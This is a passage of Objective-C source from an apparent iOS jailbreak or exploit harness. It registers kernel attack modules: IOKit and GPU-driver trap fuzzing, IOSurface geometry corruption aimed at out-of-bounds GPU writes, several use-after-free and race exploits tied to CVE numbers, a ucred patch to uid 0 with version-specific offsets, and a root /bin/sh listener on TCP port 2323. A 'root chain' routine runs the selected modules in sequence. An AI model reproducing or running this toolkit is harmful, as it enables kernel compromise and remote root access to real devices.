    [self.modules addObject:@{@"name":@"AGX scalar sweep (sel 4..17)", @"desc":@"drives four selectors on the GPU driver that SUCCEED, through the ABI half every GPU sweep had missed. The selector-4 drill found on AGXAcceleratorG13P_B0 type=1 that selectors 13, 14, 15 and 16 return KERN_SUCCESS and sel=8 returns a code seen nowhere else on this driver. They succeed because the drill drives them through IOConnectCallMethod with scalar arguments, and the volume fuzz, the shape sweeps and the per-word sweep all used IOConnectCallStructMethod which passes no scalars at all - the same blind spot that hid the AppleKeyStore selector set at types 8..15. So these four are a live surface on the GPU driver, and the question is what they do: do they take a payload, do they write, do they hand anything back. Drives them through the scalar path with the scalar array populated and both outputs captured, sweeping scalar0 across fourteen values and the scalar count across 0..4 which selects the dispatch overload.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"agx scalar") ?: RunModule(@"agx scalar"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Trap dispatch drive (IOConnectTrap2)", @"desc":@"drives the dispatch table I had written off. I closed the trap surface as unreachable because the generic IOConnectTrap is not exported - but IOConnectTrap0 through IOConnectTrap6 all are, and the selector-4 drill drives AGX sel=4 through IOConnectTrap2 and gets a driver-specific status back: the driver reads the argument handed to it, which nothing else on the surface does. The same drill shows AGX sel=13, 14, 15 and 16 returning KERN_SUCCESS through that path - four succeeding selectors on the GPU driver reached by the one table dismissed as closed. IOConnectTrap2 gives two raw 64-bit scalars with no marshalling, the shortest possible path from a userspace argument to a kernel-side one. Drives every selector through it, sweeps both arguments across twenty values each, and records every distinct selector-arg-code mapping.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"trap drive") ?: RunModule(@"trap drive"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Trap arity sweep (IOConnectTrap3..6)", @"desc":@"finds which of the 22 accepting selectors takes a size or an offset. IOConnectTrap2 found 22 selectors accepting on AGXAcceleratorG13P_B0 type=1 and three of them parsing their second argument, but two raw scalars is the smallest arity: a selector taking an offset and a length needs three, and one taking a pointer, a length and a flags word needs four or more. IOConnectTrap0 through IOConnectTrap6 are all exported, so every arity up to six raw 64-bit scalars is available. Drives the accepting selectors at arities 3 through 6 and sweeps the first and last argument of each across 36 values chosen to bracket every plausible threshold - small integers, powers of two, page boundaries and the extremes - because a selector whose answer changes at a particular size is comparing against that size, and a size comparison is what stands between a userspace integer and a kernel-side write.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"trap arity") ?: RunModule(@"trap arity"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Trap parameter sweep (sub-op selected)", @"desc":@"sweeps the parameters of the sub-operation the arity sweep found. The parsing position moves with the arity, which is the signature of a handler reading a fixed argument index rather than a fixed count: sel=4, 5, 6 at arity 2 with arg2 = 2 give a driver-specific status 0xe, and sel=6 at arity 4 with arg3 = 2 gives the same status one slot along. 0xe is not a standard IOKit code and appears for exactly one value of exactly one argument, which is the shape of a sub-operation selector. If that is what it is, the other arguments become the parameters for that sub-operation and have never been swept with it selected. Fixes the parsing argument at the value that produces 0xe and sweeps every other argument across 23 values, because a selector whose answer changes with a parameter while the sub-operation is fixed is reading that parameter, and a parameter that behaves like a size or an offset is the write path.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"trap params") ?: RunModule(@"trap params"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Trap fine threshold (one value at a time)", @"desc":@"locates the exact byte where the size parameter on the trap path changes its answer. With the sub-operation selected, sel=6 at arity 4 has a size parameter: arg3 = 2 selects the 0xe sub-operation and arg1 below the threshold keeps it while arg1 = 512 is rejected. That is a size check on a raw 64-bit scalar handed straight to the driver with no marshalling, the first size comparison found on this path. A size check that can be located can be probed: if the driver accepts N bytes but only validates a prefix, or if the check is off by one at the boundary, the boundary is the bug. Walks arg0, arg1 and arg2 one value at a time from 0 to 1024 with arg3 held at 2, so all three parameters are bounded rather than sampled.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"trap fine") ?: RunModule(@"trap fine"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Trap address hunt (pointer-shaped args)", @"desc":@"finds the address the size on the trap path sizes. sel=6 at arity 4 with arg3 = 2 takes a size in arg1 with a maximum of exactly 256, and arg0 and arg2 do nothing across 0..1024 - but a size with no address is useless, so the address is either in a position small values cannot reach or carried differently. The trap path hands the driver raw 64-bit scalars, so an address would be pointer-shaped: high bits set, low bits an offset. Earlier sweeps only put small integers and the two extremes into arg0, never the shapes a real pointer takes. Holds the sub-operation and a valid size fixed and sweeps arg0 and arg2 across userspace ranges, kernel ranges, page-aligned values and offsets, then sweeps the size at every value to its maximum with arg0 pointer-shaped. A selector whose answer changes when arg0 becomes pointer-shaped is reading an address, and an address plus a size is the pair a write needs.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"trap addr") ?: RunModule(@"trap addr"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Trap sequencing (does a predecessor unblock 0xe?)", @"desc":@"asks whether a predecessor turns the driver-specific status 0xe into 0 on the trap path. sel=6 at arity 4 with arg3 = 2 returns 0xe, which is not a standard IOKit code - every other selector at that shape returns either 0 or a standard refusal, so 0xe is this selector's own accepted-but-incomplete answer: the operation was understood and something it needs is not there yet. If that is what it means, a predecessor can supply the missing thing and 0xe would become 0, at which point the operation would actually run. This is the sequencing question applied to the trap path and it has never been asked: the sequencing sweep drove selectors through IOConnectCallStructMethod and compared return codes, while this surface is reached through IOConnectTrap. Uses a fresh connection per predecessor so the state under test is exactly this one selector ran, the mistake that made the JPEG size-threshold lead unreproducible.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"trap seq") ?: RunModule(@"trap seq"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Trap path on every connection", @"desc":@"counts the trap surface instead of assuming it. The trap drive found 22 accepting selectors on AGXAcceleratorG13P_B0 type=1 and characterised them completely - a sub-operation select, a correctly-bounded size, no address, no predecessor - but that characterisation is real for ONE connection only. IOConnectTrap0..6 are exported and take an io_connect_t, so the path is available on every one of the 150 openable connections and it has only ever been driven on the GPU. The same blind spot that hid the AppleKeyStore selector set at types 8..15 and the scalar half of the ABI: measuring one member of a set and reporting the set as measured. Drives IOConnectTrap2 across every openable connection, 32 selectors by 16 argument values, and reports which connections have accepting selectors.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"trap all") ?: RunModule(@"trap all"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOCoreSurfaceRoot trap drive", @"desc":@"characterises the one connection that both discriminates on the trap path and already has a measured kernel pointer. The trap-all sweep found 150 live connections, of which 17 accept everything - the signature of a user client with no trap handler, where IOKit default answers for every argument. Two discriminate and one was already characterised, AGXAcceleratorG13P_B0. The other is IOCoreSurfaceRoot type=0: 336 accepting calls out of 512, first accepting selector sel=6, returning 0xe00002bf, a code seen nowhere else. It matters more than the GPU because the in-process arbitrary write already reaches this surface: the IOSurface inner struct was located at IOSurfaceRef+0x08, every published field confirmed, and the kernel pointer at +0x058 shown stable across runs. A trap handler that parses on the connection whose inner struct already holds a kernel pointer is the most interesting place on the device for one to be. Drives every trap arity, every selector, both arguments swept widely including pointer shapes.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iosr trap") ?: RunModule(@"iosr trap"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSurface geometry to the GPU", @"desc":@"joins two things measured separately and never together. IOSurface geometry: the inner struct at IOSurfaceRef+0x08 lives in our heap, the magics confirm it, and overwriting width at +0x098, height at +0xa0, allocSize at +0x090 or bytesPerRow at +0xa8 makes the IOSurface API return exactly the value written - a field the kernel trusts is ours to set. The AGX trap path: 22 selectors accept raw 64-bit scalars with no marshalling, and a surface ID is a scalar. Put together: corrupt a surface's geometry far beyond its real allocation, then hand its ID to the GPU driver. A driver that computes an offset from width or bytesPerRow will compute it from our value, and a surface whose declared extent exceeds its real allocation turns a normal GPU write into an out-of-bounds one. Every call is announced first so a hang or crash names the selector, and the geometry is restored afterwards so nothing is left corrupted.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iosurface to agx") ?: RunModule(@"iosurface to agx"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSurface params under the GPU", @"desc":@"sweeps every argument with the surface ID selecting the sub-operation. The iosurface->AGX bridge found something no sweep had produced: handing AGX sel=4 the IOSurface ID in arg2 returns the same driver-specific status 0xe that arg=2 returns, so the argument this selector reads is a surface handle and a real surface selects the same sub-operation as the magic value. That matters because the surface geometry is ours to set - the bridge corrupted a 64x64 surface to w=65536 h=65536 bpr=262144 and the IOSurface API reported exactly those values. The size parameter is capped at 256 so the length of any write is bounded, but the OFFSET need not be, and the offset is what a corrupted width produces. Holds the surface ID fixed in the position that selects the sub-operation and sweeps every other argument across 23 values at four geometry settings from real to extreme.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iosr params") ?: RunModule(@"iosr params"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Async dispatch table (never called)", @"desc":@"closes the coverage hole in every sweep in this campaign. Every sweep used IOConnectCallMethod and IOConnectCallStructMethod, both of which go through IOUserClient::externalMethod and only look at the SYNC dispatch table. IOKit drivers have a second, entirely separate table - IOExternalAsyncMethodDispatch, reached through IOConnectAsyncMethod with a notification port - and the IOHID family among others implements only async methods. So the sync sweeps were structurally blind: a selector that exists only in the async table answers 0xe00002c2 to every sync call and looks exactly like one that does not exist. The oracle is a comparison of sync vs async kr for the same selector, and phase 2 drains the notification port, because an async method's real output is a notification carrying driver-controlled data rather than a return code.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"async table") ?: RunModule(@"async table"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IGMP UAF (CVE-2026-65350)", @"desc":@"probes the one lead the public 27.0.1 kwrite research leaves alive with a write gadget. Their 4-agent audit exhaustively kills every IOSurface and IPC path, but leaves two alive, and this is the one with a gadget: 8/8 reliable on device, write gadget at igmp_v1v2_queue_report (+0x58 -> +0x80/+0x88/+0x90), in_multi structs are 216 bytes, and the timer-based race window is SECONDS rather than microseconds, so unlike every other kernel race measured here it is controllable. Joining a multicast group allocates an in_multi and arms a timer-based report; dropping the membership frees the in_multi while the report queue may still hold a reference. Opens a UDP socket, does a single join/drop cycle reporting each result, then 400 cycles where the drop happens on a second socket so the in_multi is freed while this socket's reference may still be queued, then checks whether a membership that should be gone still answers. Logged to Documents/jpeguaf.log because a panic kills the streamed stdout but not the file.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"igmp uaf") ?: RunModule(@"igmp uaf"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"vm_map_copy reclaim probe", @"desc":@"attempts the one lead the public 27.0.1 kwrite research leaves alive and untouched here. Their work exhaustively kills every IOSurface and IPC path and confirms the IGMP blocker needs a v1/v2 downgrade we cannot force from the sandbox, but names vm_map_copy.cpy_data as alive: no PAC, and it allocates from kalloc.256 which is NOT type-isolated, so a same-zone reclaim is possible there unlike everywhere else probed. They also measured the OOL descriptor path dead because the descriptor pointer is PAC'd, so the value here is the copy's internal data pointer, not the descriptor that reaches it. Reaches a vm_map_copy through a mach message carrying an out-of-line descriptor: sending builds one, receiving builds another, destroying the message frees both. Allocates a port, round-trips one OOL message to confirm the path, then runs 200 cycles of send/receive/deallocate with a recognisable payload, looking for a freed slot reclaimed by our data.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"vm copy") ?: RunModule(@"vm copy"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AGX full index sweep (0..256)", @"desc":@"sweeps all 257 accepted indices of the one write-shaped selector on the entire surface. The boundary hunt found sel=4/5/6 accept arg1 in [0,256] and reject 257+, and the scalar form gave 0xe for every in-range index tested - but the full sweep has not been done, reporting the code for EACH of the 257 indices on all three selectors with six arg0 values. If the driver indexes a table with arg1, most entries return the same status but an entry whose slot holds something the driver dereferences answers differently - a different code or a fault. A single anomalous index out of 257 is the signature of a reachable pointer, and this is the only write-shaped selector found anywhere. Also hammers the boundary 3000 times to see whether the off-by-one faults under repetition.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"agx index") ?: RunModule(@"agx index"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"real surface userclient types", @"desc":@"the plane walk opened each service at the FIRST type that succeeded and stopped, so only one type per service was ever tested (IOCoreSurfaceRoot=0, AGX=1, ANE=1). A service can publish a different user-client class at each type with a different selector set - IOCoreSurfaceRoot at type 0 opens and then refuses every selector, which is what a wrong-type connection looks like. Opens each of the three real surfaces at types 0..7 separately and sweeps 0..31 on each.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"real surface types") ?: RunModule(@"real surface types"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleM2ScalerCSCDriver", @"desc":@"CVE-2026-43655: fixed-offset write +0x1fe4, no fire", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"AppleM2ScalerCSCDriver") ?: RunModule(@"AppleM2ScalerCSCDriver"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleKeyStore close-UAF", @"desc":@"CVE-2026-20637: selector 10 close race, no fire", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"AppleKeyStore") ?: RunModule(@"AppleKeyStore"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOTimeSync reachability", @"desc":@"panic weapon only - reported, never fired", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"IOTimeSync") ?: RunModule(@"IOTimeSync"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"HFS flag-nibble", @"desc":@"5/5 on 26.2b1 vs 0/5 on 26.6", @"status":@"KERNEL", @"block":[^{ return RunRootPath(@"HFS flag-nibble") ?: RunModule(@"HFS flag-nibble"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"GPU process carrier", @"desc":@"offscreen GL surface as the GPU-process entry", @"status":@"GPU", @"block":[^{ return RunRootPath(@"GPU process carrier") ?: RunModule(@"GPU process carrier"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOGPUFamily UAF (CVE-2026-64788)", @"desc":@"PUBLIC PoC, A14-tested, PRESENT on 26.2b1: IOGPUDevice::create_resource_iosurface overflow path leaves a stale resource-table entry; set_resource_purgeable then decrements trainer-controlled heap memory. Report as experiment, not a primitive.", @"status":@"ROOT2K", @"block":[^{ return RunRootPath(@"IOGPUFamily UAF") ?: RunModule(@"IOGPUFamily UAF"); } copy], @"auto":@(NO)}];
    // ---- "Тихий шёлк" stage 3/4/5 (QS27.m): live on the 27.0 builds ----
    [self.modules addObject:@{@"name":@"AVE race (CVE-2026-84607)", @"desc":@"LIVE on 27.0 beta 1-3 (guard 'EncType mismatch' absent): AVEVideoEncoder eEncType race -> kernel privileges", @"status":@"ROOT2K", @"block":[^{ return RunModule(@"AVE race"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"root patch (uid 0)", @"desc":@"ucred patch recipe with the 27.0 offsets: p_ucred=proc+0x08, cr_uid=cred+0x18 -> uid 0", @"status":@"ROOT2K", @"block":[^{ return RunModule(@"root patch"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"shelld terminal :2323", @"desc":@"system terminal: TCP:2323, /bin/sh per connection; root after the ucred patch", @"status":@"TERMINAL", @"block":[^{ return RunModule(@"shelld"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"QuickLook oracle (extension)", @"desc":@"PROVEN 18 crashes: hands crash_shading_type5.pdf to the SYSTEM QuickLook so QuickLookUIExtension renders it (the in-process battery is clean on 24A5380h)", @"status":@"PROVEN", @"block":[^{ return RunModule(@"QuickLook oracle"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"QL share sheet (extension)", @"desc":@"same crasher through UIActivityViewController - the sheet builds its preview in QuickLookUIExtension, the process that produced all 18 receipts", @"status":@"PROVEN", @"block":[^{ return RunModule(@"QL share"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Aimed write via QuickLook", @"desc":@"carries the 112611 AIMED WRITE into QuickLookUIExtension's frame: build a Type-5 PDF whose literal is the double whose IEEE-754 bits are AIM, then let the EXTENSION render it. AIM/NOUT/VPR/ROWS come from the environment, so the sweep needs no rebuild", @"status":@"ROOT2K", @"block":[^{ return RunModule(@"Aimed"); } copy], @"auto":@(NO)}];
    self.selected = [NSMutableIndexSet indexSet];
}

// MARK: - UI API
- (BOOL)rsIsRunning { return self.running; }

- (void)rsToggleModule:(NSUInteger)idx {
    if ([self.selected containsIndex:idx]) [self.selected removeIndex:idx];
    else [self.selected addIndex:idx];
    AveLog([NSString stringWithFormat:@"[*] %@ %@",
        [self.selected containsIndex:idx] ? @"selected" : @"cleared", self.modules[idx][@"name"]]);
}

- (void)rsShowLog:(void (^)(void))done { [self rsShowLogWindowFrom:nil]; if (done) done(); }

- (void)rsShowLogWindowFrom:(UIViewController *)vc {
    UIViewController *from = vc ?: g_mainVC;
    if (!from || from.presentedViewController) return;
    RSTextVC *lv = [[RSTextVC alloc] init];
    lv.modalPresentationStyle = UIModalPresentationPageSheet;
    [from presentViewController:lv animated:YES completion:nil];
}

- (NSString *)rsForensicPath {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                          NSUserDomainMask, YES) firstObject];
    return [docs stringByAppendingPathComponent:@"rs112477.log"];
}

- (NSString *)rsLastLogLines:(NSInteger)n {
    NSString *text = AveLogText();
    if (!text.length) return nil;
    NSArray *lines = [text componentsSeparatedByString:@"\n"];
    NSInteger c = lines.count;
    NSInteger from = MAX(0, c - n);
    NSMutableArray *tail = [NSMutableArray array];
    for (NSInteger i = from; i < c; i++) if ([(NSString *)lines[i] length]) [tail addObject:lines[i]];
    return [tail componentsJoinedByString:@"\n"];
}

- (void)rsProbeRoot:(void (^)(BOOL root))done {
    g_rootChanged = [done copy];   // a stack block stored in a static must be copied
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL r = RootProbe();
        dispatch_async(dispatch_get_main_queue(), ^{
            if (g_rootChanged) g_rootChanged(r);
            AveSetStatus(r ? @"root: uid 0 confirmed" : @"root: not present");
        });
    });
}

- (void)rsRunPhase:(NSString *)phase {
    if (self.running) return;
    self.running = YES;
    AvePost([NSString stringWithFormat:@"PHASE %@", phase]);
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *v = nil;
        @try {
            if ([phase isEqualToString:@"KCE"]) {
                // KCE is the first phase of both kernel modules
                v = ModIsurfUAF2();
            } else if ([phase isEqualToString:@"P2"]) {
                v = ModIsurfUAF2();
            } else if ([phase isEqualToString:@"P4"]) {
                v = ModIsurfUAF3();
            } else {
                v = @"unknown phase";
            }
        } @catch (NSException *e) {
            v = [NSString stringWithFormat:@"[phase threw] %@", e.reason];
        }
        AveLog([NSString stringWithFormat:@"    %@", v ?: @"(no result)"]);
        AvePost([NSString stringWithFormat:@"PHASEVERDICT %@ => %@", phase, v ?: @"nil"]);
        dispatch_async(dispatch_get_main_queue(), ^{ self.running = NO; });
    });
}

// MARK: - run
- (void)rsRunSelectedWithCompletion:(void (^)(void))done {
    if (self.running) { if (done) done(); return; }
    if (self.selected.count == 0) { AveLog(@"[!] nothing selected"); if (done) done(); return; }
    [self _runModules:self.selected.copy withLabel:@"RUN selected" done:done];
}

- (void)rsRunChainWithCompletion:(void (^)(void))done {
    if (self.running) { if (done) done(); return; }
    NSMutableIndexSet *chain = [NSMutableIndexSet indexSet];
    NSString *wanted[] = { @"112477", @"112611 force write", @"86950" };
    for (int ci = 0; ci < 3; ci++)
        for (NSUInteger i = 0; i < self.modules.count; i++)
            if ([self.modules[i][@"name"] rangeOfString:wanted[ci]].location != NSNotFound) {
                [chain addIndex:i]; break;
            }
    if (!chain.count) { AveLog(@"[!] chain modules not found"); if (done) done(); return; }
    [self _runModules:chain withLabel:@"ROOT CHAIN" done:done];
}

- (void)_runModules:(NSIndexSet *)set withLabel:(NSString *)label done:(void (^)(void))done {
    self.running = YES;
    AveLog([NSString stringWithFormat:@"\n=== %@: %lu ===", label, (unsigned long)set.count]);
    AvePost([NSString stringWithFormat:@"RUN n=%lu", (unsigned long)set.count]);
    [self _runIndexSet:set offset:0 done:done];
}

- (void)_runIndexSet:(NSIndexSet *)set offset:(NSUInteger)offset done:(void (^)(void))done {
    if (offset >= set.count) {
        [self rsProbeRoot:^(BOOL root) {
            AvePost([NSString stringWithFormat:@"AUTOROOT %@", root ? @"YES" : @"NO"]);
            dispatch_async(dispatch_get_main_queue(), ^{
                AveLog(@"=== DONE ===");
                AvePost(@"RUN done");
                self.running = NO;
                if (done) done();
            });
        }];
        return;
    }
    NSMutableArray *indexes = [NSMutableArray array];
    for (NSUInteger i = set.firstIndex; i != NSNotFound; i = [set indexGreaterThanIndex:i])
        [indexes addObject:@(i)];
    if (offset >= indexes.count) { [self _runIndexSet:set offset:indexes.count done:done]; return; }
    NSUInteger idx = [indexes[offset] unsignedIntegerValue];

    NSDictionary *m = self.modules[idx];
    AveLog([NSString stringWithFormat:@"\n %@ [%@]", m[@"name"], m[@"status"]]);
    AvePost([NSString stringWithFormat:@"MOD %@", m[@"name"]]);
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        CFAbsoluteTime t0 = CFAbsoluteTimeGetCurrent();
        NSString *v = nil;
        @try {
            v = ((ExploitBlock)m[@"block"])();
        } @catch (NSException *e) {
            v = [NSString stringWithFormat:@"[module threw] %@", e.reason];
        }
        double ms = (CFAbsoluteTimeGetCurrent() - t0) * 1000.0;
        AveLog([NSString stringWithFormat:@"    %@   (%.0f ms)", v ?: @"(no result)", ms]);
        AvePost([NSString stringWithFormat:@"VERDICT %@ => %@", m[@"name"], v ?: @"nil"]);
        dispatch_async(dispatch_get_main_queue(), ^{
            [self _runIndexSet:set offset:offset + 1 done:done];
        });
    });
}
@end

